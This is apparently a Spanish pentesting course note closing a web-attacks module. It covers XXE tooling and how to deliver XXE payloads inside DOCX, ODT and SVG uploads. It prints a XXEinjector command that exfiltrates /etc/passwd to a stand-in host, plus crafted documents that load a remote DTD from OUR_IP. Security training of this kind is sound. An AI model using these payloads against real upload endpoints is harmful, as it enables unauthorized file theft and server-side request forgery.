---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - XXE
  - Tipo/Arsenal
Descripción: "XXEinjector con sus modos, la entrega del payload dentro de documentos ofimáticos y SVG, y los canales OOB sin montar infraestructura"
Fecha de actualización: 2026-12-11
Nota previa: "[[19 - Detección, evasión y prevención de XXE]]"
Nota siguiente: "[[21 - Playbook de XXE]]"
Area: "[[XXE.base|XXE]]"
---

Arsenal para detectar y explotar XXE: exploitation automática, entrega vía ficheros (el vector moderno), y detección ciega con canales OOB. Cierra el módulo [[00 - Introducción a los Web Attacks|Web Attacks]].

# Explotación automática

## XXEinjector

<mark style="background: #ADCCFFA6;">La herramienta de referencia</mark> (Ruby, de enjoiz). Automatiza **todos** los métodos: básico, CDATA, error-based y OOB ciego, con `php://filter` incorporado. Guardas la petición de Burp en un fichero con el marcador `XXEINJECT` tras la primera línea del XML:

```http
POST /blind/submitDetails.php HTTP/1.1
Host: 10.129.201.94
Content-Type: text/plain;charset=UTF-8

<?xml version="1.0" encoding="UTF-8"?>
XXEINJECT
```

Y lo lanzas indicando el fichero a leer y el modo OOB:

```shell-session
$ ruby XXEinjector.rb --host=OUR_IP --httpport=8000 --file=/tmp/xxe.req --path=/etc/passwd --oob=http --phpfilter
```

Los ficheros exfiltrados quedan en `Logs/`. Soporta `--oob=http` y <mark style="background: #FFB86CA6;">`--oob=ftp`, que es el que conviene para datos largos</mark>: FTP no tiene el límite de longitud de una URL, así que un fichero de varios KB llega de una pieza en lugar de truncado.

# Entrega vía ficheros (XXE moderno)

Como la superficie XXE hoy vive en subidas de documentos/imágenes ([[19 - Detección, evasión y prevención de XXE|detección]]), estas herramientas **inyectan el payload dentro** del fichero:

| Herramienta | Formatos | Uso |
| - | - | - |
| **oxml_xxe** | `DOCX`, `XLSX`, `PPTX`, `ODT`, `SVG`, `PDF`, `JPG`, `GIF` | Empotra el XXE en el XML interno del documento; ideal para funciones de "subir CV/avatar/factura" |
| **docem** | `docx`, `odt`, `pptx` | Inserta payloads XXE y XSS en documentos ofimáticos de forma masiva |

Flujo típico: generas un `.docx`/`.svg` malicioso con `oxml_xxe`, lo subes al objetivo y observas el callback OOB.

## El método manual, que no caduca

`oxml_xxe` y `docem` llevan años sin mantenimiento, así que <mark style="background: #FF5582A6;">conviene saber hacerlo a mano</mark>: son cuatro comandos y funciona con cualquier formato y cualquier versión.

<mark style="background: #ADCCFFA6;">Un `.docx`, `.xlsx`, `.pptx` u `.odt` es un fichero ZIP con XML dentro</mark>. Se descomprime, se inyecta y se vuelve a comprimir:

```shell-session
$ mkdir payload && cd payload
$ unzip -q ../original.docx
$ ls
[Content_Types].xml  _rels  docProps  word
```

El punto de inyección preferente es `[Content_Types].xml`, y la razón es concreta: <mark style="background: #FF5582A6;">es el primer fichero que lee cualquier procesador OOXML</mark> para saber qué contiene el paquete, así que se parsea **antes** de cualquier validación del contenido del documento. `word/document.xml` solo se parsea si el paquete ya se consideró válido.

```shell-session
$ head -1 '[Content_Types].xml'
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
```

Se inserta el `DOCTYPE` justo después de la declaración y se referencia la entidad en algún valor del documento:

```xml
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!DOCTYPE Types [
  <!ENTITY % remote SYSTEM "http://OUR_IP:8000/xxe.dtd">
  %remote;
  %oob;
]>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
```

Y se recomprime, con un detalle que arruina muchos intentos:

```shell-session
$ zip -q -r ../evil.docx . -x '.*'
```

> [!warning]+ El `mimetype` de los formatos ODF
> Para `.odt`, `.ods` y `.odp` (OpenDocument) el orden importa: <mark style="background: #FFB8EBA6;">el fichero `mimetype` debe ser el primero del ZIP y estar almacenado **sin comprimir**</mark>, o el procesador rechaza el paquete antes de parsear nada. La secuencia correcta es:
> ```shell-session
> $ zip -q -X -0 ../evil.odt mimetype
> $ zip -q -X -r ../evil.odt . -x mimetype '.*'
> ```
> `-0` guarda sin compresión y `-X` omite los atributos extra. En OOXML (`.docx` y compañía) esta restricción no existe.

Con **SVG** es todavía más simple, <mark style="background: #ADCCFFA6;">porque un SVG *es* XML y no hay contenedor que recomprimir</mark>:

```xml
<?xml version="1.0"?>
<!DOCTYPE svg [
  <!ENTITY % remote SYSTEM "http://OUR_IP:8000/xxe.dtd">
  %remote;
  %oob;
]>
<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
  <text x="10" y="20">&content;</text>
</svg>
```

<mark style="background: #8000E1A6;">Súbelo donde se acepte una imagen</mark> —avatar, logotipo, adjunto— y espera el callback. Y cuando la aplicación **rasteriza** el SVG a PNG, el texto incluido puede acabar **dibujado en la imagen de salida**: un canal de exfiltración visual que no necesita salida de red. Es el caso que más sorprende y uno de los más reportados en programas con subida de avatares.

| Formato | Punto de inyección | Nota |
| - | - | - |
| `.docx` / `.xlsx` / `.pptx` | `[Content_Types].xml` | Se parsea primero, antes de validar |
| `.odt` / `.ods` / `.odp` | `content.xml` o `META-INF/manifest.xml` | Respetar el `mimetype` sin comprimir |
| `.svg` | Directo, es XML | Si se rasteriza, exfiltración visual |
| `.xlsx` con hojas externas | `xl/workbook.xml`, `xl/externalLinks/` | Vector de SSRF adicional |
| `.pdf` con XFA o XMP | El XML embebido | Depende del procesador |

# Detección ciega (OOB)

- <mark style="background: #FFB86CA6;">**Burp Collaborator**</mark> (Burp Pro): genera dominios únicos y detecta callbacks DNS/HTTP del servidor víctima → confirma XXE ciego sin ver datos. Burp Scanner encadena automáticamente el XXE encontrado con el callback OOB para triaje rápido.
- **interactsh** (ProjectDiscovery): alternativa **open-source** a Collaborator. Levanta tu propio servidor de interacción o usa el público:

```shell-session
$ interactsh-client
# genera un dominio; úsalo en la entidad externa y observa los hits DNS/HTTP
```

- **Burp Scanner** (Pro): detecta XXE reflejado y ciego de forma automatizada; primer barrido en cualquier engagement.

# Payloads y encoding

- **PayloadsAllTheThings – XXE** y **payload-box/xxe-injection-payload-list**: colecciones de payloads (file read, SSRF, OOB, WAF bypass, por lenguaje).
- `iconv -f UTF-8 -t UTF-16BE payload.xml` para el [[19 - Detección, evasión y prevención de XXE|bypass de WAF por doble encoding]].
- **CyberChef** para montar/desmontar el `base64` de la exfiltración.

> [!important]+ Flujo recomendado
> 1. **Detección**: Burp Scanner + Collaborator/interactsh sobre todos los endpoints que huelan a XML (y probar `Content-Type: application/xml` en los JSON). 2. **Superficie oculta**: subir un `.docx`/`.svg` de `oxml_xxe` en cada función de upload. 3. **Explotación reflejada**: manual o XXEinjector con `php://filter`/CDATA. 4. **Ciego**: XXEinjector `--oob` o payload OOB manual hacia interactsh. 5. **Sin salida a internet**: error-based con [[19 - Detección, evasión y prevención de XXE|reutilización de DTDs locales]].

Con esto cerramos el módulo **Web Attacks**. Los tres sub-temas —[[01 - Introducción a HTTP Verb Tampering|Verb Tampering]], [[06 - Introducción a IDOR|IDOR]] y [[14 - Introducción a XXE|XXE]]— comparten la misma lección: atacar el control de acceso y la configuración, no solo la sanitización de entrada.

> [!info]+ Fuentes de referencia
> - XXEinjector — [enjoiz/XXEinjector](https://github.com/enjoiz/XXEinjector)
> - [oxml_xxe](https://github.com/BuffaloWill/oxml_xxe) · [docem](https://github.com/whitel1st/docem)
> - ProjectDiscovery — [interactsh](https://github.com/projectdiscovery/interactsh)
> - PortSwigger — [Testing for XXE with Burp](https://portswigger.net/burp/documentation/desktop/testing-workflow/input-validation/xxe-injection/testing)
> - PayloadsAllTheThings — [XXE Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XXE%20Injection)
